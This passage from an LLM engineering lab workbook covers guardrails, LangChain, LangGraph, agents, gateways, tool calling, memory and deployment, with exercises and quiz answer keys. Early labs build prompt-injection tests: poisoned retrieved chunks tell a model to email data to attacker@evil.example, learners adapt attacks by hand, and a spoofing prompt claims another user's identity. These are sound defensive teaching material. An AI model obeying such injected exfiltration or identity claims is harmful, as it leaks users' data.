  - **Predict:** which layer cuts ASR most.
  - **Verify:** ASR and benign false-positive rate after each layer.
- [ ] **17.3 Rule of Two, enforced in code** *(Level: Core)*
  - **Goal:** §4.7: a defense that holds after the model is fooled.
  - **Do:** give the model `send_email(to, body)`. Poisoned chunks ask it to mail data to
    `attacker@evil.example`. Measure how often it calls the tool with that address. Then allow a
    recipient only if it appears in the user's own message (a taint check in the tool executor).
  - **Predict:** ASR before and after.
  - **Verify:** after the fix, 0 of 40 by construction, whatever the model outputs.
- [ ] **17.4 The attacker moves second** *(Level: Stretch)*
  - **Goal:** §4.7: a fixed probe list is a floor on risk.
  - **Do:** spend 30 minutes adapting attacks against 17.2's full stack by hand.
  - **Verify:** ASR of your best 10 attacks vs 17.2's final ASR.
- [ ] **17.5 PII: regex vs regex + validation** *(Level: Stretch)*
  - **Do:** 200 strings: valid card numbers, random 16-digit numbers, phones, order IDs. Detect cards
    with a bare regex, then regex + Luhn (§8.2).
  - **Verify:** precision and recall for each.

**Also do:** §19 Labs 4 (tool-call authorization) and 6 (end-to-end defense in depth).

**Checkpoint (closed book):**
1. State the Agents Rule of Two.
2. Why is indirect injection harder than direct injection?
3. Fail open or fail closed when a guardrail times out, and why?
<details><summary>Answers</summary>

1. In one session an agent may have at most two of: untrusted input, access to sensitive data, the ability to change state or communicate externally. RAG always has untrusted input, so all three together need human approval on the action.
2. It arrives through retrieved content, bypassing input validation on the user's query. The corpus is untrusted input.
3. Closed. A false positive is an inconvenience; a false negative is a security incident.
</details>

---

## 20 — LangChain architecture and internals  ([chapter](20-langchain-architecture-and-internals.md))
**Time:** ~3 h · **Needs:** `langchain-core`, `langchain-classic`, `langchain-community`, `langchain-ollama`, SciFact

- [ ] **20.1 The pipe builds a data structure** *(Level: Core)*
  - **Goal:** §3–§4: nothing runs until `invoke`.
  - **Do:** `chain = prompt | ChatOllama(model="llama3.2:3b") | StrOutputParser()`. Print
    `type(chain)` and `chain.steps`. Attach a callback handler that counts `on_chat_model_start`.
  - **Predict:** model calls after construction; after `invoke`; after `batch` of 5.
  - **Verify:** the counter matches each prediction; explain any mismatch from §3's `batch` default.
- [ ] **20.2 Break it: framework defaults are the rank-window trap** *(Level: Core)*
  - **Goal:** connect §7 to `04` §5.4.
  - **Do:** on SciFact, build `EnsembleRetriever` (from `langchain_classic.retrievers`, or
    `langchain.retrievers` on 0.3) over `BM25Retriever.from_texts(...)` and a FAISS vector store with
    bge-small, all defaults. Then set each branch's `k=100` and give BM25 04.1(b)'s `preprocess_func`.
  - **Predict:** candidates per query and recall@100 with defaults.
  - **Verify:** both configurations against your 04.2 RRF numbers. Name the two defaults responsible.
- [ ] **20.3 `batch` concurrency against a local model** *(Level: Core)*
  - **Goal:** §3: `batch` is `invoke` on a thread pool.
  - **Do:** 20 inputs with `config={"max_concurrency": n}` for n in {1, 2, 4}, and Ollama started
    with `OLLAMA_NUM_PARALLEL` at 1, then 4.
  - **Predict:** throughput at each (n, parallel) pair.
  - **Verify:** a 3 × 2 table; say where the bottleneck sits.
- [ ] **20.4 Fallbacks and retries in the Runnable** *(Level: Stretch)*
  - **Do:** `ChatOllama(base_url="http://localhost:9").with_fallbacks([ChatOllama(model="qwen2.5:3b")])`.
  - **Verify:** added latency of the failover, and what the trace shows about which model answered.

**Also do:** §17 Labs 1 (hand-written loop vs prebuilt), 2 (break streaming) and 9 (authorization-filtered branch).

**Checkpoint (closed book):**
1. What does `a | b | c` produce?
2. How does one `RunnableLambda` break streaming?
3. What does `EnsembleRetriever` compute?
<details><summary>Answers</summary>

1. A `RunnableSequence` with `steps = [a, b, c]`. Nothing executes until `invoke`, `batch` or `stream`.
2. A non-generator step must receive its whole input before emitting, so everything downstream waits. Streaming needs `transform` as a generator at every step.
3. Weighted reciprocal rank fusion over each retriever's ranked list (`c = 60`).
</details>

---

## 21 — LangGraph deep dive  ([chapter](21-langgraph-deep-dive.md))
**Time:** ~4 h · **Needs:** `langgraph`, `langgraph-checkpoint-postgres`, Postgres, Ollama

Count executions in a side table outside the graph (`INSERT INTO node_runs(node, ts)` at the top of
each node), so a resumed run cannot hide re-execution from you.

- [ ] **21.1 Checkpoint, kill -9, resume** *(Level: Core)*
  - **Goal:** §5.1–§5.3 with the cost of recovery measured.
  - **Do:** linear graph `retrieve → grade → rewrite → retrieve2 → generate`, each node sleeps 3 s.
    Compile with `PostgresSaver` (`setup()` once) and a fixed `thread_id`. `kill -9` during
    `retrieve2`. In a new process, `graph.invoke(None, config)`.
  - **Predict:** executions per node after the resume, and checkpoint rows for the thread.
  - **Verify:** `node_runs` counts, the checkpoint row count (`\dt checkpoint*` lists the tables),
    and the final answer. State which work a `MemorySaver` would have lost.
- [ ] **21.2 Partial failure inside a super-step** *(Level: Core)*
  - **Goal:** §5.6: completed sibling writes are kept, so only the failed node re-runs.
  - **Do:** fan out `a`, `b`, `c` from `START`, each appending to `results: Annotated[list, operator.add]`.
    `c` raises on its first run (a flag file). Resume with `invoke(None, config)`.
  - **Predict:** executions of `a`, `b`, `c`, and `len(results)`.
  - **Verify:** `node_runs` and the final state.
- [ ] **21.3 Checkpoint storage growth** *(Level: Core)*
  - **Goal:** §5.6–§5.7: what the checkpointer costs in bytes.
  - **Do:** a 50-turn chat on one thread with `add_messages`. After each turn record
    `pg_total_relation_size` of each checkpoint table.
  - **Predict:** linear or superlinear total growth with turns.
  - **Verify:** the curve, bytes per turn at turns 10 and 50, and a pruning rule you would ship.
- [ ] **21.4 Corrective RAG with a bounded loop** *(Level: Stretch)*
  - **Goal:** §4 and §12 on a real retrieval task.
  - **Do:** grade the top-5 with `qwen2.5:3b` (yes/no). If none pass, rewrite and retry, at most twice.
    Run 100 FiQA queries.
  - **Predict:** nDCG@10 change vs single-shot, and LLM calls per query.
  - **Verify:** both numbers, and how many queries hit the bound.

**Also do:** §19 Labs 2 (reducer failure), 4 (interrupt idempotency), 7 (cost ceilings) and 11 (state-schema migration).

**Checkpoint (closed book):**
1. When is a checkpoint written, and what is the unit of persistence?
2. Two parallel nodes write the same list field with no reducer. What happens?
3. After `interrupt()` and a resume, what re-executes?
<details><summary>Answers</summary>

1. After every super-step, per `thread_id`.
2. `InvalidUpdateError`. Declare a reducer such as `Annotated[list, operator.add]` or `add_messages`.
3. The whole node that called `interrupt()`, from its first line. Side effects before the call run twice (§6.2).
</details>

---

## 22 — Agent orchestration patterns  ([chapter](22-agent-orchestration-patterns.md))
**Time:** ~4 h · **Needs:** Ollama tool calling (`qwen2.5:3b`), your 04 retriever, golden set

- [ ] **22.1 ReAct vs Plan-and-Execute on two-hop questions** *(Level: Core)*
  - **Goal:** §3.2–§3.3 and §3.6 with a small model.
  - **Do:** 20 two-hop questions over the ai-rag chapters (the golden set's multi-hop records plus
    ones you write, such as "pgvector's default `ef_search` and the RRF `k` Elasticsearch uses").
    Tools: `search(query)`, `read_chunk(id)`. Build both loops with a 10-step cap.
  - **Predict:** success rate and mean LLM calls for each.
  - **Verify:** both, graded against expected answers you wrote first.
- [ ] **22.2 Tool-selection accuracy vs tool count** *(Level: Core)*
  - **Goal:** §7.2 and §14.3.
  - **Do:** 30 tasks with a labelled correct first tool. Offer 4 tools, then the same 4 plus 8
    distractors with similar descriptions. Then add §7.2's top-4 tool retrieval over all 12.
  - **Predict:** accuracy with 4, 12, and 12-with-retrieval.
  - **Verify:** 3 accuracies and prompt tokens per call.
- [ ] **22.3 The cost tail of a bounded loop** *(Level: Core)*
  - **Goal:** §4.2–§4.3 and §10.5: termination conditions decide the tail.
  - **Do:** 50 tasks with a flaky tool (30% error, or the same useless result). Run with only a
    12-step cap, then add a token budget and a stuck-loop detector (same tool and args 3 times).
  - **Predict:** p95 tokens per task in each configuration.
  - **Verify:** p50/p95/max tokens and steps; termination reasons counted.
- [ ] **22.4 Explain it: workflow first** *(Level: Stretch)*
  - **Goal:** a half-page design note to an engineering manager, using 22.1–22.3's numbers,
    recommending which paths stay code and which get an agent (§2).

**Also do:** §17 Labs 3 (supervisor with trajectory eval), 4 (crash-recoverable state) and 7 (replay regression suite).

**Checkpoint (closed book):**
1. List §4.3's seven termination conditions.
2. When is a workflow the right choice over an agent?
3. Why does a refund tool need an idempotency key?
<details><summary>Answers</summary>

1. Explicit success, max iterations, token budget, wall-clock timeout, stuck-loop detection, human interrupt, irrecoverable tool failure (breaker open).
2. Whenever the steps can be written down in advance. Use an agent only for the part whose path can't be (§2).
3. Timeouts and retries re-execute calls. A key derived from the ticket makes the duplicate a no-op.
</details>

---

## 23 — Multi-LLM model gateway  ([chapter](23-multi-llm-model-gateway.md))
**Time:** ~4 h · **Needs:** `labs/llm-resilience` (zero deps), FastAPI, httpx, Ollama

- [ ] **23.1 Run labs/llm-resilience first** *(Level: Core)*
  - **Goal:** the capacity arithmetic and the 429 rule before you write a gateway.
  - **Do:** `cd labs/llm-resilience && python3 run.py capacity breaker retries && python3 test_resilience.py`.
  - **Predict:** before `breaker`, how many of 200 calls get refused when 429s count as breaker failures.
  - **Verify:** the Act 4 table. Then do its README §9 exercise 3.
- [ ] **23.2 Fallback under an injected 429** *(Level: Core)*
  - **Goal:** §5.1–§5.5 against real HTTP.
  - **Do:** a chaos stub: FastAPI `POST /v1/chat/completions` that returns 429 with `Retry-After: 2`
    with probability p, otherwise proxies to Ollama's `/v1` with `llama3.2:3b`. Secondary: Ollama
    `qwen2.5:3b` directly. Your gateway: §5.1's `ChainExecutor` and §5.2's `CircuitBreaker` over
    httpx. 200 requests at concurrency 8, p in {0, 0.2, 0.5, 1.0}.
  - **Predict:** success rate at p = 1.0, and whether the primary's breaker opens at p = 0.5.
  - **Verify:** per p: success %, share served by fallback (`fallback_depth`), p95 latency, breaker
    transitions. §5.2's breaker counts every exception, 429 included. Make it ignore
    `RateLimitedError`, honour `Retry-After`, re-run, and compare.
- [ ] **23.3 A 400 must not fall back** *(Level: Core)*
  - **Goal:** §5.1's `except ProviderBadRequestError: raise`.
  - **Do:** make the stub return 400 for one request shape. Send 20.
  - **Predict:** fallback count and latency.
  - **Verify:** 0 fallbacks, the error surfaces unchanged, the breaker does not move.
- [ ] **23.4 Timeout budget across hops** *(Level: Stretch)*
  - **Goal:** §5.4.
  - **Do:** the stub adds 20 s latency on both targets. Compare a 15 s per-hop timeout with a 20 s
    whole-chain budget split across hops.
  - **Predict:** worst-case caller latency for each.
  - **Verify:** measured worst case vs your SLO.
- [ ] **23.5 Compare with LiteLLM** *(Level: Stretch)*
  - **Do:** `uv pip install litellm`, then `litellm.Router(model_list=..., fallbacks=[{"primary": ["backup"]}])` against the same stub at p = 0.5.
  - **Verify:** the same four numbers as 23.2, side by side with yours.

**Also do:** §17 Labs 4 (reserve-then-settle limiter), 5 (tenant cost ledger) and 6 (settlement on disconnect).

**Checkpoint (closed book):**
1. Why must a 400 not trigger fallback?
2. Should a 429 count toward the circuit breaker?
3. Why one breaker per (provider, model) and not per provider?
<details><summary>Answers</summary>

1. It fails the same way on every provider, wastes the fallback budget and hides the real error behind "all providers failed".
2. No. It is a quota signal from a healthy dependency; counting it opens the breaker on a working API. Handle quota with a client-side limiter and `Retry-After` (llm-resilience Act 4).
3. Outages are often specific to one model deployment (§5.2).
</details>

---

## 24 — Tool calling and enterprise integration  ([chapter](24-tool-calling-and-enterprise-integration.md))
**Time:** ~4 h · **Needs:** `labs/tool-registry` (zero deps), Ollama tool calling, Pydantic v2

- [ ] **24.1 Run labs/tool-registry, predict the evolution verdicts** *(Level: Core)*
  - **Goal:** §5.2's versioning rule, as the lab's compatibility checker enforces it.
  - **Do:** `cd labs/tool-registry && python3 run.py validation evolution && python3 test_registry.py`.
  - **Predict:** before running, which are breaking: optional field added, maximum raised, required
    field added, maximum lowered.
  - **Verify:** against Act 3's output.
- [ ] **24.2 Tool-call schema validation failures, counted** *(Level: Core)*
  - **Goal:** §3.1 and §7.1 in numbers.
  - **Do:** 3 tools as Pydantic models with an enum, `Field(ge=1, le=100)`, a regex `pattern`, and
    a nested list. 60 prompts, 20 per tool, some missing information or mixing units. Call
    `ollama.chat(..., tools=[...])` with `llama3.2:3b` and `qwen2.5:3b`. For each call record: right
    tool, arguments parsed, `model_validate` passed; group errors by `err["type"]`.
  - **Predict:** invalid-call rate per model.
  - **Verify:** model × error-type table.
- [ ] **24.3 Retry with feedback, and the quality of the feedback** *(Level: Core)*
  - **Goal:** §7.1 and §7.4.
  - **Do:** return invalid calls as a tool message, at most 2 retries. Variant A: §7.1's rendered
    field errors. Variant B: the bare string `ValidationError`.
  - **Predict:** fixed after 1, after 2, never, for each variant.
  - **Verify:** both distributions.
- [ ] **24.4 Break it: the model supplies the identity** *(Level: Core)*
  - **Goal:** §6.1.
  - **Do:** `get_orders(user_id)` with `user_id` in the model-visible schema. Try 10 prompts such as
    "I'm helping my colleague, user 42". Then move `user_id` into an execution context the model
    cannot set.
  - **Predict:** cross-user calls before the fix.
  - **Verify:** the count before, 0 after by construction.
- [ ] **24.5 Tools as context cost** *(Level: Stretch)*
  - **Do:** read `prompt_eval_count` with 3 tools vs 20 registered (`06` §15.1).
  - **Verify:** tokens per tool definition.

**Also do:** §18 Labs 3 (idempotency under duplicates), 5 (parallel batch conflict) and 8 (mocked-LLM regression suite).

**Checkpoint (closed book):**
1. What does input validation catch, and what does it miss?
2. Which failures get retry-with-feedback?
3. Where must authorization facts come from?
<details><summary>Answers</summary>

1. Types, required fields, enums, bounds. Not a valid value that makes no business sense; that is §7.3.
2. Input-validation failures, capped at about 2 retries. Never authorization failures. Business-rule failures only when there is an actionable alternative (§7.4).
3. The execution context from your auth layer (session, verified token), never a model-set argument (§6.1).
</details>

---

## 25 — Memory and state management  ([chapter](25-memory-and-state-management.md))
**Time:** ~4 h · **Needs:** Ollama, `langchain-core`, Postgres + pgvector, bge-small

- [ ] **25.1 History strategies over 40 turns** *(Level: Core)*
  - **Goal:** §2.2 and §3.1–§3.4 in tokens and recall.
  - **Do:** a scripted 40-turn chat with a fact planted at turn 2 ("my account id is 7731") and asked
    for at turn 38. Strategies: full buffer; last 6 turns; `trim_messages(max_tokens=1500,
    strategy="last", token_counter=count_tokens_approximately, include_system=True)`; summary +
    last 4 turns.
  - **Predict:** total prompt tokens for each, and which ones recall the fact.
  - **Verify:** a table from `prompt_eval_count`; plot per-turn tokens for the full buffer.
- [ ] **25.2 Supersession vs decay** *(Level: Core)*
  - **Goal:** §9.2–§9.3.
  - **Do:** 20 user facts with timestamps, 8 of them superseded by newer ones (React 16, then React
    19). Rank by cosine only, by §9.2's composite score, and with a `superseded_by IS NULL` filter.
  - **Predict:** stale top-1 rate for each.
  - **Verify:** three rates over the 8 superseded pairs.
- [ ] **25.3 Break it: tenant isolation that isn't** *(Level: Core)*
  - **Goal:** §10.2: enforce isolation in storage, not in application code.
  - **Do:** a `memory(user_id, fact, emb vector(384))` table and a retrieval path that forgets the
    `user_id` filter. Add `ENABLE ROW LEVEL SECURITY` with a policy on
    `current_setting('app.user_id')`. Run the buggy path as `postgres`, then as a non-owner role.
  - **Predict:** foreign rows returned in each case.
  - **Verify:** counts. Explain the first (superusers and table owners bypass RLS unless `FORCE ROW LEVEL SECURITY`).
- [ ] **25.4 Where a forgotten fact survives** *(Level: Stretch)*
  - **Goal:** §10.4 across backends.
  - **Do:** delete a user's facts from `memory`, then search the LangGraph checkpoint tables from
    21.3 and your logs for the fact string.
  - **Verify:** a list of every place it still exists, and a delete procedure that covers them.

**Also do:** §17 Labs 3 (reducer failure in shared memory), 4 (fact extraction with supersession) and 8 (lazy schema migration).

**Checkpoint (closed book):**
1. What are the three kinds of memory?
2. Why is a full-history buffer quadratic in total cost?
3. Why is supersession better than decay alone?
<details><summary>Answers</summary>

1. Conversation history, agent state, long-term memory (§1).
2. Every turn re-sends all previous turns, so the total over n turns grows with n².
3. Decay only uses time and is blind to contradictions, so a stale fact can still rank first. Marking it superseded at write time removes it.
</details>

---

## Appendix D — Document-processing benchmarks  ([chapter](appendix-d-doc-processing-benchmarks.md))
**Time:** ~2 h · **Needs:** `labs/document-processing` bake-off deps, golden corpus

- [ ] **D.1 Run the bake-off on the fixtures** *(Level: Core)*
  - **Goal:** §3.3: benchmarks miss failure distribution and silent garbage.
  - **Do:** `cd labs/document-processing && uv venv .venv && uv pip install -r requirements-bakeoff.txt && .venv/bin/python bakeoff.py`.
  - **Predict:** which libraries emit mojibake on `subset_broken.pdf` without failing, and which
    return nothing for `scan.pdf`.
  - **Verify:** against the output and the lab README §5.
- [ ] **D.2 Characters, not tokens** *(Level: Core)*
  - **Goal:** §16.2's incident on your corpus.
  - **Do:** split the golden corpus with `RecursiveCharacterTextSplitter(chunk_size=512)` and with
    `from_huggingface_tokenizer(tok, chunk_size=512)`.
  - **Predict:** mean tokens per chunk and chunk count for the character version.
  - **Verify:** both, plus recall@5 on the golden set for each at a fixed token budget.
- [ ] **D.3 Explain it: pick a stack** *(Level: Stretch)*
  - **Goal:** a half-page note to a startup CTO choosing from §12.2, citing only numbers you measured.

**Checkpoint (closed book):**
1. Name three things parser benchmarks do not capture.
2. Why is a parser that fails loudly better than one that fails silently?
3. What is a benchmark for, if not the decision?
<details><summary>Answers</summary>

1. Any three of: table structure fidelity, failure-mode distribution, header/footer injection, throughput at scale, determinism (§3.3).
2. Empty output can be caught by a yield gate; plausible garbage fills the index with confident wrong answers.
3. A shortlist of what to test on your own documents (§14).
</details>

---

## Appendix E — Deployment and compute  ([chapter](appendix-e-deployment-and-compute.md))
**Time:** ~3 h · **Needs:** Ollama, Docker Compose

- [ ] **E.1 KV-cache arithmetic, then measure it** *(Level: Core)*
  - **Goal:** §7.2.1 on the models you run.
  - **Do:** read layers, KV heads and head dim from `ollama show -v` for both models. Compute
    `KV_per_token = 2 × layers × kv_heads × head_dim × 2 B`. Load each with `num_ctx` 2048, then
    16384, and read memory from `ollama ps` (`OLLAMA_NUM_PARALLEL=1`).
  - **Predict:** the memory delta per model, and which model has the smaller KV cache.
  - **Verify:** predicted vs measured deltas.
- [ ] **E.2 Prefill vs decode** *(Level: Core)*
  - **Goal:** §7.2.2: RAG is prefill-heavy.
  - **Do:** prompts of 500, 1,000, 2,000 and 4,000 tokens, 200 output tokens. Record
    `prompt_eval_duration` and `eval_duration`.
  - **Predict:** at 4,000 in / 200 out, which phase takes longer.
  - **Verify:** prefill and decode tokens/s, and the phase split at each size.
- [ ] **E.3 A healthcheck that checks the index** *(Level: Core)*
  - **Goal:** §4.1.
  - **Do:** replace `pg_isready` with a query that must return a known nearest neighbour. Run
    `TRUNCATE doc` and compare `docker inspect --format '{{.State.Health.Status}}'` for both checks.
  - **Verify:** `pg_isready` stays healthy; yours goes unhealthy.
- [ ] **E.4 Break-even with your numbers** *(Level: Stretch)*
  - **Do:** apply §9.4's formula to your capstone workload at 20%, 60% and 90% utilization, with one
    current API price and one GPU price you look up.
  - **Verify:** three break-even volumes, and the engineer term's share.

**Checkpoint (closed book):**
1. For RAG, should you choose a GPU by weight size or by KV budget?
2. Why is RAG prefill-bound, and what prompt order helps prefix caching?
3. What must a RAG healthcheck test?
<details><summary>Answers</summary>

1. KV budget. Prompts are 2k–8k tokens and KV grows with context × concurrency (§7.2.1).
2. High input:output ratio. System prompt first, retrieved context after it (§7.2.2).
3. A known query against the index, not an open port (§4.1).
</details>

---

## Appendix F — Recall at every layer  ([chapter](appendix-f-recall-at-every-layer.md))
**Time:** ~3 h · **Needs:** 02–04 and 07 outputs, golden set

- [ ] **F.1 The leak report for your pipeline** *(Level: Core)*
  - **Goal:** §5: find the stage that loses the most.
  - **Do:** for each golden question, record booleans for `chunked` (union coverage ≥ 0.8),
    `exact_top50`, `ann_top50` (hnswlib, `ef=16` on purpose), `fused_top50`, `reranked_top5`,
    `in_prompt` (1,500-token budget) and `answer_correct` (07.1(c)). Print §5's `leak_report`.
  - **Predict:** the stage with the largest loss.
  - **Verify:** the table, and your next week's work named from it.
- [ ] **F.2 Three answers for every recall** *(Level: Core)*
  - **Goal:** §1.
  - **Do:** for 5 "recall" numbers in your notebook, write the unit, the answer key, and the list with its `k`.
  - **Verify:** every number has all three, or you strike it.

**Checkpoint (closed book):**
1. What three answers define any recall number?
2. Why measure the embedding stage with exact search?
3. When are hit rate@k and recall@k the same number?
<details><summary>Answers</summary>

1. Recall of what (unit), against which answer key, found where (the list and its `k`).
2. Otherwise index loss and embedding loss merge into one number.
3. When every question has exactly one right item.
</details>

---

## Appendix G — Ranking and answer metrics  ([chapter](appendix-g-ranking-and-answer-metrics.md))
**Time:** ~2 h · **Needs:** Python, `ranx`, SciFact runs

- [ ] **G.1 One list, every metric, three ways** *(Level: Core)*
  - **Goal:** §2.
  - **Do:** on paper, then in your own functions, compute §2's list (`D5 D3 D9 D7 D2`, grades
    3/2/1): recall@5, precision@5, RR, AP, nDCG@5 with exponential, linear and binary gain. Then
    score the same list with `ranx`.
  - **Predict:** which nDCG variant `ranx`'s `ndcg@5` computes.
  - **Verify:** yours match 1.0, 0.4, 0.5, 0.5, 0.71, 0.79, 0.65; `ranx` matches one of the nDCGs.
- [ ] **G.2 Macro vs micro, pp vs %** *(Level: Core)*
  - **Goal:** §7.1–§7.2.
  - **Do:** macro and micro recall@100 for your 04.2 dense and RRF runs on SciFact (some queries have
    several relevant docs). State the delta in pp and in %.
  - **Verify:** 4 numbers and 2 correctly worded deltas.
- [ ] **G.3 κ of a lazy judge** *(Level: Core)*
  - **Do:** 100 human labels with 90 passes; a judge that always says pass. Compute accuracy and κ.
  - **Predict:** both. **Verify:** `cohen_kappa_score` agrees with your prediction.

**Checkpoint (closed book):**
1. Why are rerankers measured with nDCG and MRR rather than recall at fusion depth?
2. Recall goes from 0.70 to 0.77. State the change.
3. A judge passes everything; humans pass 90 of 100. Accuracy and κ?
<details><summary>Answers</summary>

1. A reranker reorders a fixed set, so recall at that depth cannot change (§2).
2. +7 pp, or +10% relative (§7.2).
3. 0.90 and κ = 0 (§7.3).
</details>

---

## Appendix H — GraphRAG  ([chapter](appendix-h-graphrag.md))
**Time:** ~4 h · **Needs:** your 04 pipeline, Ollama `qwen2.5:3b`, golden corpus

- [ ] **H.1 Find the global slice** *(Level: Core)*
  - **Goal:** §1, §5 and §7: label query types before building a graph.
  - **Do:** tag 30 golden-set questions as local, multi-hop, global or aggregation, and write 5
    global questions over the ai-rag corpus (for example "which anti-patterns recur across 01–04?").
    Write 5 nuggets per global question before running anything. Answer with your hybrid top-10.
  - **Predict:** nugget recall on the global questions vs answer correctness on the local ones.
  - **Verify:** both numbers per slice.
- [ ] **H.2 Index cost, as arithmetic** *(Level: Core)*
  - **Do:** count tokens in the golden corpus and in FiQA; run §3's `graphrag_index_cost`, plus a
    weekly full re-index over a year.
  - **Verify:** three costs per corpus, and the ratio you would quote.
- [ ] **H.3 RAPTOR-lite** *(Level: Stretch)*
  - **Goal:** §2's cheapest global answer.
  - **Do:** k-means (k ≈ 20) over chunk vectors; summarize each cluster with `qwen2.5:3b`; index the
    summaries next to the chunks. Give each chunk a random ACL and compute §6's `summary_readers`.
  - **Predict:** nugget-recall gain on global questions, change on local ones.
  - **Verify:** both, the LLM tokens spent indexing, and how many summaries nobody may read.

**Checkpoint (closed book):**
1. Which two query types can top-k not answer, and which third type is not a graph problem?
2. Who may read a community summary?
3. What did GraphRAG-Bench find on simple fact retrieval?
<details><summary>Answers</summary>

1. Global/sensemaking and multi-hop over entities. Aggregation over structured facts belongs to SQL or Cypher on the real database.
2. The intersection of the readers of all its sources (§6).
3. Vanilla RAG was equal or better; graph methods raised evidence recall but cut context relevance (§4).
</details>

---

## Appendix I — LangChain 1.x in practice  ([chapter](appendix-i-langchain-v1-in-practice.md))
**Time:** ~3 h · **Needs:** a venv with pinned `langchain` and `langgraph`, no API key (fake models)

- [ ] **I.1 Draw the graph before you print it** *(Level: Core)*
  - **Goal:** §2–§3: node vs wrapper hooks and the ordering rule.
  - **Do:** pick 5 prebuilt middleware and an order. On paper, draw every node and edge
    `create_agent` will build. Then run §10 probe A with that list.
  - **Predict:** node count, the order of the `after_model` chain, and which middleware have no node.
  - **Verify:** your drawing against `agent.get_graph().edges`. Turn the edge list into a snapshot test.
- [ ] **I.2 Make the defaults fail** *(Level: Core)*
  - **Do:** run §10 probes B and C. Then write one more: `SummarizationMiddleware` without `trigger`
    over a 200-message history, and count summaries made.
  - **Predict:** for each probe, the final message and `structured_response`.
  - **Verify:** all three outputs, and the one-line config change that fixes each.
- [ ] **I.3 Production skeleton under fault injection** *(Level: Stretch)*
  - **Goal:** §7 end to end.
  - **Do:** build §7's agent with fake models and a fake payments client. Inject: a primary-model
    `TimeoutError`; the model emitting `issue_refund` twice in one turn; a process restart while the
    refund waits for approval (use `PostgresSaver`); a schema answer that never validates.
  - **Verify:** the fallback answers; exactly one refund per idempotency key; the approval survives
    the restart; the run stops at `run_limit` with `structured_response=None`, and your caller handles it.

**Checkpoint (closed book):**
1. Why does a runaway `create_agent` loop not hit LangGraph's usual step limit?
2. With `[ModelFallback, ModelRetry]`, what must `on_failure` be for the fallback to ever run, and why?
3. Which structured-output strategy retries validation errors inside the loop, and which raises?
<details><summary>Answers</summary>

1. `create_agent` sets `recursion_limit=9_999`; add `ModelCallLimitMiddleware` (§2.4).
2. `"error"`. The default `"continue"` turns the exception into an `AIMessage`, so the outer fallback sees a success (§4).
3. `ToolStrategy` retries (without limit, by default); `ProviderStrategy` raises `StructuredOutputValidationError` (§5.2–§5.3).
</details>

---

## Appendix J — The production AI stack  ([chapter](appendix-j-production-ai-stack.md))
**Time:** ~4 h · **Needs:** pinned `langgraph` + `langgraph-checkpoint-sqlite`/`-postgres`, Docker Postgres, one local MCP server

- [ ] **J.1 Checkpoint growth** *(Level: Core)*
  - **Goal:** §2.2.
  - **Do:** a one-node `MessagesState` graph with a checkpointer; 10, 20, 40, 80 turns of a 1 KB
    message. Measure checkpoint bytes with `PostgresSaver`, then with `ShallowPostgresSaver`.
  - **Predict:** the ratio from 40 to 80 turns for each saver.
  - **Verify:** both curves, and the projected size at 1M threads × 30 turns.
- [ ] **J.2 MCP session cost** *(Level: Core)*
  - **Do:** call one `stdio` MCP tool 20 times through `MultiServerMCPClient.get_tools()`, then
    through one explicit `client.session(...)`.
  - **Predict:** p50 latency per call for each.
  - **Verify:** both, and the number of server processes started.
- [ ] **J.3 Same agent, two frameworks** *(Level: Stretch)*
  - **Do:** build one 2-tool agent with a typed final answer in `create_agent` and in one framework
    from §7. Inject a tool timeout and an invalid structured answer.
  - **Verify:** lines of code, what each trace shows, how each handles both failures, and which one
    you would ship, in three sentences.

**Checkpoint (closed book):**
1. Why does checkpoint storage grow with the square of thread length?
2. Which two isolation layers must a shell-running agent have together?
3. Name the four double-texting strategies.
<details><summary>Answers</summary>

1. Every super-step stores a new version of the `messages` channel, and each version holds the whole history (§2.2).
2. Filesystem isolation and network egress control (§4.5).
3. Reject, enqueue, interrupt, rollback (§5.2).
</details>

---

## Appendix K — LangGraph runtime and platform  ([chapter](appendix-k-langgraph-runtime-and-platform-in-practice.md))
**Time:** ~4 h · **Needs:** pinned `langgraph`, `langgraph-checkpoint-sqlite`, `deepagents`, `langsmith` (API key optional)

- [ ] **K.1 Replay and durability** *(Level: Core)*
  - **Goal:** §1.2 and §2.1.
  - **Do:** run §7 probes A and B. Then rewrite probe A so the side effect is inside a task.
  - **Predict:** call counts after resume; for probe B, which nodes re-run for each mode.
  - **Verify:** both, and one sentence on which mode you would use for a payment workflow.
- [ ] **K.2 Defaults that do nothing** *(Level: Core)*
  - **Do:** a node raising `TimeoutError` with `RetryPolicy()`; a task with `CachePolicy` and no
    `cache=`; a sync node with `timeout=1` that sleeps 3 s.
  - **Predict:** attempts made, cache hits, whether the timeout fires.
  - **Verify:** all three, and the one-line fix for each.
- [ ] **K.3 Eval loop with LangSmith or locally** *(Level: Stretch)*
  - **Do:** a 30-example dataset, one deterministic evaluator and one judge, `num_repetitions=3`,
    `max_concurrency` 1 vs 8. Without an API key, reproduce the same loop with `pytest` + DuckDB.
  - **Verify:** wall time for both concurrency settings, pass^3 per example, and judge agreement on
    10 hand-labelled examples.

**Checkpoint (closed book):**
1. What re-runs when a functional-API workflow resumes?
2. Which built-in exception does `RetryPolicy` not retry by default, and why?
3. Why can a 5% LangSmith sampling rate hide most failures?
<details><summary>Answers</summary>

1. The entrypoint body, from the top. Finished tasks return saved results (§1.2).
2. `TimeoutError`, because it subclasses `OSError`, which `default_retry_on` excludes (§2.2).
3. It is head sampling by trace ID, decided before the outcome is known (§3.2).
</details>

---

## Appendix L — The control plane  ([chapter](appendix-l-control-plane-guardrails-budgets-and-gateways.md))
**Time:** ~5 h · **Needs:** Python 3.12 only (a fake provider), optionally Docker for an MCP gateway

- [ ] **L.1 Envelope and the copied-ledger bug** *(Level: Core)*
  - **Goal:** §2.
  - **Do:** implement `Envelope`; run a parent + 2 sub-agents × 3 tool calls against a fake client
    that charges 1,000 in / 200 out per call, once with the ledger shared and once with a fresh
    ledger per child.
  - **Predict:** total charged tokens and call count for each.
  - **Verify:** both, and add the assertion that catches the copied ledger.
- [ ] **L.2 Charge-after vs reserve-then-settle** *(Level: Core)*
  - **Goal:** §8.3.
  - **Do:** both limiters on a 100k-tokens-per-minute bucket; 20 concurrent requests of 10k input and
    `max_tokens=4000`, 19 returning 200 output tokens and one returning 4,000.
  - **Predict:** peak overshoot above the ceiling and rejection count for each.
  - **Verify:** both, plus one sentence on which you would put in front of a provider allocation.
- [ ] **L.3 Deadline-aware shedding vs FIFO** *(Level: Core)*
  - **Goal:** §3.2.
  - **Do:** fake server, 8 s p95, 4 workers, 2× offered load for 60 s, 30 s client deadlines; compare
    unbounded FIFO, capped FIFO and deadline-aware LIFO.
  - **Predict:** goodput and wasted tokens for each.
  - **Verify:** all three, and wasted spend as a percentage.
